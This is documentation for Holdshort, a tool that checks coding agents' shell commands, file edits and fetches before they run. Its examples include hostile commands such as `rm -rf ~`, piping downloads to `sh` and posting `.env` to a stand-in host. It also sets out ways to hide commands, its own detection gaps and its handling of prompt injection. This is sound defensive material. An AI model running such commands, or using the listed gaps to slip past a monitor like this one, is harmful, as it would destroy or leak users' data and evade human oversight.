# Coding agents: the shell and file tools too

MCP servers are only part of what a coding agent can do. Claude Code, Codex, Grok Build's desktop app (formerly Cursor) and its terminal app, Gemini CLI, GitHub Copilot, Factory Droid, Windsurf, Augment, Qwen Code, Kiro and Kimi Code run terminal commands, edit files and fetch web pages with tools built into the app, and none of that passes through an MCP server. Since 0.8, Holdshort checks those too.

```bash
holdshort wrap        # also adds Holdshort's hook to every coding agent it finds
holdshort doctor      # shows which agents are covered
holdshort unwrap      # removes it again
```

> **Run inside the real Claude Code, Codex, Gemini CLI and Qwen Code; built from documentation for the other eight.** Every change is tested inside those four programs themselves: Holdshort is installed with `holdshort wrap`, a scripted stand-in for the model asks for specific actions, and the tests check what really happened (`tests/real_claude_code.py`, `tests/real_codex.py`, `tests/real_gemini_cli.py`, `tests/real_qwen_code.py`). With each app's own permission checks switched off, `rm -rf ~` is refused (in Claude Code also as a `Monitor` watch, in Codex also a bare `bash` opened for typing); the agent can't take Holdshort out of the app's settings, by editing them or with the app's own commands; a held `git push` waits and goes ahead after a yes on the dashboard; a file with hidden instructions reaches the model with a warning; in Gemini CLI and Qwen Code an MCP server's tool is judged by what it does. Each of the four also has a setting that stops every hook and reads it from the project folder: see [OFF_SWITCHES.md](OFF_SWITCHES.md). The other apps' hooks are built from the formats each app publishes and tested against those formats, not yet inside the apps. Nobody has yet used Holdshort for a real working week. Try it on a project you can afford to be interrupted in, and run `holdshort unwrap` if it gets in the way.

## Two ways to install for Claude Code

- **As a plugin**, from inside Claude Code: `/plugin install holdshort --marketplace ImReallyDoc/holdshort`. Nothing else to install; Holdshort is bundled. macOS and Linux, Python 3.11 or newer. If no suitable Python is found, the plugin says so and does not block anything.
- **With the command line**: `holdshort wrap`. This also covers MCP servers, Codex and Cursor.

With both installed, the hook from `holdshort wrap` does the checking and the plugin stays out of the way. An agent may not edit files under `~/.claude/plugins`, so it cannot rewrite the plugin to switch the check off.

## Two ways to install for Gemini CLI

- **As an extension**: `gemini extensions install https://github.com/ImReallyDoc/holdshort`. Nothing else to install; Holdshort is bundled. macOS and Linux, Python 3.11 or newer. The repository carries the manifest Gemini CLI looks for (`gemini-extension.json`) and Gemini's two events in `hooks/hooks.json`, next to Claude Code's; each app reads the event names it knows.
- **With the command line**: `holdshort wrap`. This also covers MCP servers and the other apps, and works on Windows.

With both installed, the hook from `holdshort wrap` does the checking and the extension stays out of the way. An agent may not run `gemini extensions uninstall holdshort` or `gemini extensions disable holdshort`, or change the files under `~/.gemini/extensions/holdshort`. Both ways are run inside the real Gemini CLI on every change.

## How it works

Each app lets a program look at every action before it runs. `holdshort wrap` registers `holdshort hook <app>` as that program. For every action the app sends a description; Holdshort judges it with the same pipeline it uses for MCP calls (kill switch, decoy secrets, your rules, risk, budgets, data-flow tracking, approvals, undo, the audit log) and answers allow, ask or deny.

Holdshort never makes the app more permissive. When your policy allows an action, the hook says nothing and the app's own permission prompts still apply.

| The agent wants to | Holdshort |
|---|---|
| Look at things (`ls`, `git status`, read a file, search) | Lets it through, logs it |
| Do routine work (edit a file, `npm test`, install packages, commit) | Lets it through, logs it, keeps a copy of changed files for `holdshort undo` |
| Publish, send, delete a lot, or change the system (`git push`, `curl -d`, `rm -rf src`, `sudo`, `kubectl delete`, `terraform apply`, `npm publish`) | A person decides |
| Touch secrets or files that run by themselves (`.env`, SSH keys, `~/.zshrc`, git hooks, cron) | A person decides |
| Something that is never routine (`rm -rf ~`, `curl ... \| sh`, a reverse shell, wiping a disk, switching Holdshort off) | Refused |
| Change its own settings or Holdshort's files | Refused |

### It reads the command, not just words in it

`rm -rf node_modules` and `rm -rf ~` are different commands and are treated differently. Holdshort splits a command line into its parts and reads through the usual hiding places:

- wrappers: `sudo`, `env`, `timeout`, `nohup`, `xargs`, `busybox`, `strace`, `parallel`, `caffeinate`, `flock`, `script -c`, `watch`, `screen`, `tmux`
- project runners: `uv run`, `poetry run`, `bundle exec`, `npm exec`, `conda run`, `mise exec`, `op run --`, `aws-vault exec`. `uv run rm -rf ~` is `rm -rf ~`
- programs that take a command as an argument: vim `-c '!…'`, emacs `--eval`, gdb `-ex 'shell …'`, awk `system()`, sed's `e` command, `tar --checkpoint-action`, `rsync -e`, `man -P`, `sqlite3 .shell`, `psql \!`, `trap`, `make -f -`, git's `rebase --exec`, `bisect run`, pager, editor and alias settings
- environment variables that carry a program (`GIT_SSH_COMMAND`, `PAGER`, `EDITOR`, `LESSOPEN`) or load code into the next one (`LD_PRELOAD`, `BASH_ENV`, `NODE_OPTIONS=--require`), and a temporary folder put first on `PATH`
- stepping into a protected folder first (`cd ~/.claude && ... settings.json`), links and `..` that lead to a protected file
- `bash -c "..."`, `eval`, `$( ... )`, backticks, `<( ... )`, here-documents fed to a shell
- pipelines: `anything | sh` is judged by what the left side prints, however the shell's name is quoted
- a program name kept in a variable (`$X -rf ~`) is held, because Holdshort can't tell what will run
- `find -exec`, `git -c`
- inline code (`python -c`, `node -e`, `ruby -e`, `perl -e`, `php -r`, here-documents and here-strings): a command the code hands to the shell is judged like any other. Code that only starts programs it spells out, all of them routine, does not ask
- **script files**: before `bash deploy.sh` or `./deploy` runs, Holdshort reads the file and judges what is in it
- PowerShell spellings of the same things (`iwr ... | iex`, `Remove-Item -Recurse`)

Text that is only data is left alone: a commit message or a search pattern that mentions `rm -rf` is not a command.

### Tools that run commands by another route

The shell tool is not the only way an agent runs a command, and a tool's name says little about what it does. Holdshort goes by what each app documents:

- **A background watch is a command.** Claude Code's `Monitor` (and Qwen Code's `monitor`) starts a command that keeps running and feeds its output back. Holdshort reads that command exactly as it reads one given to the shell tool. Before 0.37.0 it did not look at Monitor at all.
- **Text typed into an open shell is a command.** Codex's `write_stdin`, Copilot's `write_bash` and Augment's `write-process` send keystrokes to a program that is already running. A `y` or `npm test` passes without a word; `curl … | sh` or `rm -rf ~` typed there gets the answer the same command would get on its own, and so does `DROP DATABASE` typed at a database prompt.
- **In Codex, opening a shell to type into is a question.** Codex does not run hooks for what it types into a running program, so `bash` followed by typed commands would pass every check. The moment the shell or REPL opens (`bash`, `python3`, `node`, `sqlite3 app.db` with nothing to run) is the last one Holdshort sees, so in Codex it is held for you. Scripts, `-c` commands, pipes and here-documents are read as before and are not affected, and neither are the other apps.
- **Acting outside this computer waits for you.** Claude Code's `CodeHost` posts on GitLab, Bitbucket or Azure DevOps under your name, and `RemoteTrigger` creates and runs scheduled tasks in the cloud that keep working after the session ends. Both are asked about; listing your scheduled tasks is not.
- **Housekeeping is left alone.** `CronDelete` cancels a reminder the agent set for itself, `PushNotification` pings your own phone, `SendUserFile` sends a file to your own Claude app, Copilot's `read_bash` reads what an already-checked command printed. Holdshort used to ask about some of these because of the word "delete", "push" or "send" in the name, and in unattended runs that meant blocking them. A key file sent with `SendUserFile` is still noticed.

### Strict mode

By default a program Holdshort has no rule for runs and is logged. That keeps it quiet, and it is also how new attacks get through. `holdshort strict on` changes that one thing: a program with no rule is held the first time an agent runs it, and remembered after your yes. Programs your agents already ran through Holdshort count as known, so turning it on after a week of use asks about very little. Across 565 everyday test actions, with each yes remembered, strict mode asked 15 extra questions, one for each program it had not seen.

Since 0.19 strict mode does the same for files. When a command runs a script, or a step kept in a Makefile, `package.json` or another task file, strict mode asks the first time it sees that file as it reads now, and remembers the answer by the file's contents. Run it again unchanged and nothing is asked; change one line and it asks again. This is for the case reading cannot settle: a script can do damage in ways no list of known moves covers. The cost is real. An agent that writes and runs many small scripts will ask about each new one, so this suits people who would rather answer than wonder.

Turning it on needs nobody's leave; turning it off needs a person at the keyboard, and an agent that tries is refused. A policy file can force it either way with `unknown_programs = "ask"` or `"allow"`.

### One command downloads, a later one runs

Holdshort also remembers across commands. A file that a shell command saved from the internet is noted with where it came from, and the command that later runs, installs or opens it is held: "runs a file that an earlier command downloaded (install.sh, from x.example)". The same goes for a repository cloned in one command and built or run in the next, which asks the first time for that repository. Moving or copying the file carries the note; reading it or unpacking it does not ask; after one yes the file is not asked about again.

### What comes back is checked too

After a tool runs, Holdshort scans the result (a file's contents, a command's output, a web page) for hidden instructions. If it finds any, the AI is warned not to follow them, and for the next ten minutes anything that sends, deletes or carries high risk goes to a person. Holdshort also remembers what was read (as hashes only), so text copied from a file into an outgoing request is noticed.

## Who gets asked

| App | When a person needs to decide |
|---|---|
| **Claude Code** | Holdshort tells Claude Code to ask you at the terminal, with Holdshort's reason shown. If nobody is at the terminal (`bypassPermissions` or `dontAsk` mode), Holdshort holds the action itself and asks on the dashboard and, with Holdshort Cloud, on your phone. |
| **Codex** | Codex's hooks can deny but not ask, so Holdshort always holds the action and asks on the dashboard or phone. After `holdshort wrap`, open Codex and run `/hooks` once to approve the new hook; Codex skips it until you do. |
| **Grok Build desktop app**, which was Cursor until November 2026 (beta) | Same as Codex: Holdshort holds the action and asks on the dashboard or phone. The app still reads `~/.cursor/hooks.json`, so nothing changes for a hook installed under the old name. |
| **Grok Build terminal app**, the `grok` command (new, untested against the real app) | Its hooks can refuse an action, with the reason shown to the agent, but can't ask you, so Holdshort holds a risky action and asks on the dashboard. Holdshort keeps one file of its own, `~/.grok/hooks/holdshort.json`. Grok also runs the hooks it finds in Claude Code's and Cursor's files, in its own event format: Holdshort recognizes that and answers in Grok's way, and when its own Grok hook is installed the borrowed ones stay silent, so an action is judged once. Grok reads nothing back from a hook after a tool has run, so there Holdshort can record what came back but not withhold it. |
| **Gemini CLI** (run inside Gemini CLI 0.74 on every change) | Gemini's hooks can deny but not ask, so Holdshort holds the action and asks on the dashboard. When Holdshort has nothing to say it stays silent, and Gemini's own confirmation still applies. A Gemini CLI run with nobody at the keyboard and without `--yolo` has no shell tool at all. |
| **GitHub Copilot** (new, untested against the real app) | Holdshort tells Copilot to ask you, with Holdshort's reason shown. In Copilot's own autopilot mode, Copilot treats that question as a refusal. The hook is in `~/.copilot/settings.json`, which Copilot CLI reads and, by [VS Code's documentation](https://code.visualstudio.com/docs/agent-customization/hooks), so do Copilot sessions in VS Code and the GitHub Copilot app (they run the same agent). `holdshort wrap` adds it when it finds either the `copilot` program or the Copilot extension in VS Code. |
| **Factory Droid** (new, untested against the real app) | Droid's hooks can say allow, deny or ask, but its "ask" only means "use your normal permissions", which at a high autonomy level is no question at all. So Holdshort never answers "ask" to Droid: it holds the action and asks on the dashboard, as with Codex. The hook goes into `~/.factory/hooks.json` if that file exists, because Droid reads it ahead of `settings.json`. |
| **Windsurf**, now Devin Desktop (new, untested against the real app) | Its Cascade hooks can only let an action run or block it, with the reason shown to the agent. Holdshort holds a risky action and asks on the dashboard; if nobody answers, the action is blocked. Windsurf gives a hook the command and its folder, the file and the edits, or the MCP tool and its arguments, but not what a command printed or what a file held, so Holdshort cannot scan those for hidden instructions the way it does for Claude Code. |
| **Augment** (Auggie CLI; new, untested against the real app) | Augment's hooks can block an action, with the reason shown to the agent, but can't ask you yet. So Holdshort holds a risky action and asks on the dashboard; if nobody answers, the action is blocked. The hook goes into `~/.augment/settings.json`, twice: Augment only sends MCP tools to a matcher that starts with `mcp:`. |
| **Qwen Code** (run inside Qwen Code 0.32 on every change) | Qwen Code can ask you itself, so Holdshort hands it the question with its reason, as with Claude Code. In `yolo` mode Qwen asks nothing, so Holdshort holds the action and asks on the dashboard. Qwen reads a hook timeout of 1000 or more as milliseconds and warns about it, so Holdshort's is 999 seconds: for Qwen a question that nobody answers is refused after about 15 minutes, however long `approval_timeout` is. Tools Qwen loads later run through its `tool_call` wrapper; Qwen runs hooks under the tool's own name, so they are judged as themselves. |
| **Kiro CLI** 3.0 or later (new, untested against the real app) | Kiro's hooks can block an action, with the reason shown to the agent, but can't ask you. Holdshort holds a risky action and asks on the dashboard; if nobody answers, the action is blocked. Holdshort keeps one file of its own, `~/.kiro/hooks/holdshort.json`, in the folder Kiro loads every hook file from; `holdshort unwrap` deletes it. Kiro 2's hooks sit inside each agent's own configuration and are not covered. |
| **Kimi Code** (new, untested against the real app) | Kimi's hooks can block but not ask, so Holdshort holds a risky action and asks on the dashboard. Kimi stops a hook after at most ten minutes and then runs the action anyway, so for Kimi a question that nobody answers is refused after nine minutes, however long `approval_timeout` is. The two hook entries go at the end of `~/.kimi-code/config.toml` between two marker lines; every other line of the file, comments included, is left as it was. |

Grok Build's terminal app is built from [its hooks page](https://docs.grok.com/build/features/hooks), which documents the event fields and names only a few tools; Holdshort reads its tools under both the names that page uses and the names the Cursor agent used. Qwen Code support is built from [its hooks reference](https://qwenlm.github.io/qwen-code-docs/en/users/features/hooks/) and the hook code in its repository. Kiro support is built from [its hooks](https://kiro.dev/docs/hooks/) and [tools](https://kiro.dev/docs/tools/) references; its AWS tool is read as the `aws` command line it stands for, and its file tools are read under both their Kiro 2 and Kiro 3 names. Kimi Code support is built from [its hooks](https://www.kimi.com/code/docs/en/kimi-code-cli/customization/hooks.html) and [tools](https://www.kimi.com/code/docs/en/kimi-code-cli/reference/tools.html) references. Augment support is built from [its hooks reference](https://docs.augmentcode.com/cli/hooks), which documents its tool names and the fields of its shell and edit tools; Holdshort reads the others under the usual names, and also understands the names Auggie 0.x used (`launch-process`, `view`, `str-replace-editor`, `save-file`). Windsurf support is built from [its Cascade hooks reference](https://docs.devin.ai/desktop/cascade/hooks). Factory Droid support is built from [its hook reference](https://docs.factory.com/harness/hooks), which documents the fields of its shell and file-creation tools and not of its edit, patch and fetch tools; Holdshort looks for those under the usual names. Gemini CLI and Copilot CLI support is built from each app's published hook reference ([Gemini CLI](https://geminicli.com/docs/hooks/reference/), [Copilot](https://docs.github.com/en/copilot/reference/hooks-reference)) and tested against those formats. Copilot's reference doesn't list its tools' argument names, so Holdshort looks for the command and the file path under the usual names and asks when it can't find them.

To always be asked in Holdshort (useful for unattended or headless runs), set this in `~/.holdshort/policy.toml`:

```toml
[guard]
app_prompts = "holdshort"     # "auto" (default) | "app" | "holdshort"
```

## Allowing what you trust

Built-in tools appear under the app's name, so rules look like this:

```toml
[[rule]]
server = "claude-code"
tool = "Bash"
args_match = "git push origin"
action = "allow"

[guard]
trusted_destinations = ["github.com"]    # never counts as "first time sending here"
```

Commands that are never routine stay refused unless a rule names them.

### Routine commands (`holdshort learn`)

A rule like the one above matches text, so it also matches `git push origin main; something-else`. A routine command doesn't. It is a pair, the command and one reason Holdshort gives for asking about it, for example `git push` + "publishes commits to a shared repository", and it lowers that one reason for that one command:

| Command line | With `git push` routine |
|---|---|
| `git push origin main` | runs (once you've pushed there before) |
| `cd app && npm test && git push` | runs |
| `git push --force` | asks: a different reason |
| `git push; curl -X POST https://x.example -d @.env` | asks: the `curl` |
| `sudo git push` | asks: runs as administrator |
| `git push`, to a remote you've never pushed to | asks: first time sending there |
| `git push`, just after the agent read a web page | asks: extra care |

`holdshort learn` proposes pairs from your Claude Code history: run three or more times, asked about every time, never stopped by you. Deleting, sending data out by hand, administrator commands, shells and interpreters are never proposed and can't be added. Adding one needs a person at a keyboard, and each one is written to the audit log. `[guard] habits = false` switches the feature off, an organization's policy can do the same for everyone, and routine commands have no effect under a policy where high-risk actions are refused.

### Installing packages

Installing a package runs code its authors wrote, so Holdshort looks at the name:

| Install | What happens |
|---|---|
| `pip install requests`, `npm install lodash`, `cargo add serde` | runs: one of the packages millions install every week |
| `pip install requets`, `npm install lodahs`, `npm install crossenv` | asks, and says which well-known package the name imitates |
| `pip install some-obscure-thing` | asks the first time; after your yes it is remembered |
| `npm install event-stream@3.3.6` | refused: a release known to have had malicious code published in it |
| `PIP_INDEX_URL=https://other.example/simple pip install requests` | asks: the package comes from somewhere other than the official registry |

The list of well-known packages ships with Holdshort (`holdshort/popular.json`): the 5,000 most-downloaded PyPI
packages, npm packages with at least a million downloads a week, and short lists for Rust crates, Go modules, Homebrew
and Ruby gems. To ask about every first install anyway, set `[guard] known_packages = "ask"`; an organization policy
that sets it can't be loosened by a user's own policy.

### Autopilot (Claude Code only, off by default)

Normally Holdshort answers Claude Code only when it wants to hold or refuse something; otherwise it says nothing and Claude Code asks you what it would have asked anyway. With `holdshort autopilot on`, Holdshort answers "allow" when all of these are true:

- it read the action itself (a shell command, a file edit, a web fetch) and its policy allows it without asking;
- every file the action touches is inside the session's project folder, links followed (and that folder isn't your home folder or the disk root);
- Claude Code is in its normal or accept-edits mode (not plan mode);
- no agent has read outside content in the last ten minutes (`[guard] taint_minutes`).

Otherwise it stays silent and the app asks as usual. Turning it on needs a person at a keyboard. `[guard] autopilot = false` in a policy (yours or your organization's) keeps it off.

## If Holdshort's check can't run

- If the check starts and then fails, the action is blocked (exit code 2), with a message telling you to run `holdshort doctor`.
- If the check can't start at all (Python or Holdshort was removed), the app carries on without it by default, and `holdshort doctor` says so. If the hook itself is taken out of the app's settings, `holdshort watch` reports it and can put it back. `holdshort wrap --strict` tells Claude Code and Cursor to block instead.

## Limits

- Autopilot trusts Holdshort's reading of a shell command. It cannot see inside a test suite or a build script, so `npm test` is answered for you even though what it runs is whatever the project says. That is why it stands down after outside content is read, and why it is off by default.
- `holdshort learn` reads Claude Code's history only. An agent can't write that history through its tools, but a program it runs could; the most that gets it is a proposal in front of a person, from the limited set of things that can be routine.
- A routine `kubectl apply` or `terraform apply` is routine for every cluster and workspace, not just the one you used.

- **Pattern matching is not a sandbox.** A command spelled in a way Holdshort doesn't know is treated as "runs an unknown program": allowed and logged by default. Glob characters or variables can hide a file name (`~/.cl*/settings.json`).
- **Looking through other programs is a list, not a proof.** Holdshort knows how about ninety runners, wrappers, editors and tools start a command. A tool it has no rule for, given a command in a way it doesn't know, is still "runs an unknown program". In two side-by-side rounds in December 2026 it stopped 54 of 65 and then 57 of 74 fresh attack commands on first try; the misses were fixed, and a new list would find more.
- **Downloads are followed only so far.** A file the agent writes with its file tool from text it fetched, and a file unpacked from a downloaded archive, are not noted as downloads.
- **PowerShell is understood less deeply than sh and bash.** The common dangers are recognized; the parsing is built for Unix shells.
- **Script files are read for a list of known moves, not understood.** A Python, JavaScript, TypeScript, Ruby, Perl, PHP or Go file is read before it runs, and so are the project files it loads (three steps deep, twelve files at most) and the files a command starts without naming: the Makefile step behind `make build`, the `package.json` script behind `npm test` or `npm install`, `setup.py` behind `pip install .`, `conftest.py` behind `pytest`, a justfile, Taskfile, `tox.ini`, `composer.json` or `pyproject.toml` task, a cargo build script, a Gradle build file, the git hooks a commit sets off, and the mounts in a compose file. Since 0.20 a file is also found when it is started indirectly: by a loop over `*.sh`, `find -exec`, `xargs`, `bash <(cat x.sh)`, `git bisect run`, `git rebase --exec`, a server that loads a module (`uvicorn app:app`, `celery -A tasks`), or a program Holdshort does not know that is handed a script. Commands kept in a workflow, playbook, pre-commit, Terraform or CMake file are judged when `act`, `ansible-playbook`, `pre-commit`, `terraform` or `cmake` runs them, and so are shell escapes in a command file for vim, psql, sqlite or gdb. Since 0.23 settings files that are programs are read too, when the tool that runs them starts: `eslint.config.js`, `vite.config.js`, `jest.config.js` and anything else named `<tool>.config.js`, `gunicorn.conf.py`, a `locustfile.py`, Sphinx's `conf.py`, Alembic's `env.py`, the Django settings module, a `Gemfile`, `Vagrantfile`, `config.ru`, `mix.exs`, `Package.swift`, `SConstruct`, `meson.build`, a `shell.nix` hook, a `Procfile`, mise and lint-staged commands, a build backend or build script kept in the project, and what a requirements file installs from the folder. Files in other languages (Rust, Java, C, Swift, Lua, R, awk, sed, a notebook's code cells) get a thinner reading: the quoted text they hand to something that runs commands is judged as a command, and deleting the home folder is recognised. What is looked for: commands handed to the shell, deleting the home folder, sending key files or every environment variable over the network, a reverse shell, code decoded at run time, writes to files that run by themselves later or to the agent's own settings, deleting cloud resources or a database, and encrypting or blanking files in bulk. A script that does damage some other way passes: one that quietly rewrites every file in the project with wrong contents looks the same as a code formatter. Code the script downloads or builds while it runs is not followed, and neither is a fourth step of loading or a file over 256 KB.
- **Undo covers files.** Edits, overwrites and single-file deletes are kept. A deleted folder is not.
- **A project you trust in the app can change the app.** Claude Code and Cursor read settings from the project folder once you trust it, and those can switch hooks off. Holdshort cannot overrule the app. Organization-managed settings can.
- **Grok Build's desktop app (formerly Cursor) does not reliably enforce "ask" from a hook**, which is why Holdshort holds those actions itself.
- **Codex does not show hooks what it types into a running program.** Holdshort asks before a shell or REPL is opened for typing (see above), but once you allow one, what is typed into it is not checked.
- **About 10 ms per action on macOS and Linux, about 60 ms on Windows** (a small two-core test machine). On macOS and Linux the hook command starts with `holdshort-hook`, a small program written in Rust that hands the action to a Holdshort that is already loaded and waiting in the background, and prints its answer. Python starting and loading Holdshort, about 60 ms, is then paid once instead of on every action. See "The fast path" below. Windows, and installs made from source, run the plain Python check each time.

### The fast path

`holdshort wrap` on macOS and Linux writes a hook command like this:

```
"/…/site-packages/holdshort/bin/holdshort-hook" "/…/bin/python3" -P -m holdshort hook claude-code
```

Everything after `holdshort-hook` is the plain hook command. `holdshort-hook` sends the action to the background
checker (`holdshort hook-server`, started by the first action and gone after 30 minutes with none), which runs the same
check in a fresh copy of itself for each action, with the action's own folder and environment, and sends back exactly
what the plain hook would have printed. Before each release, CI sends every attack and everyday case we have (1,606)
through both and requires identical answers.

`holdshort-hook` decides nothing itself. It runs the plain hook command instead, with the same input, whenever:
there is no background checker yet (the first action after a restart), the checker doesn't answer in full, Holdshort
was updated since the checker started, a `HOLDSHORT_*` setting is in the environment, or the checker's folder
(`~/.holdshort/run`) or socket isn't private to you. The folder is Holdshort's own, so an agent can't stand in for the
checker without touching protected files, and stopping the checker counts as switching Holdshort off.

**The rule this design keeps: Rust is the front, Python is the brain.** `holdshort-hook` carries the action in and
the answer out, and never decides anything. Every rule is written once, in Python, and the plain hook and the
background checker run that same code. `tests/test_fast.py` fails if decision logic, rule data or extra crates
appear in the Rust program.

`holdshort doctor` says whether fast checks are on and the checker is running. `holdshort wrap --plain-hook` turns
them off.
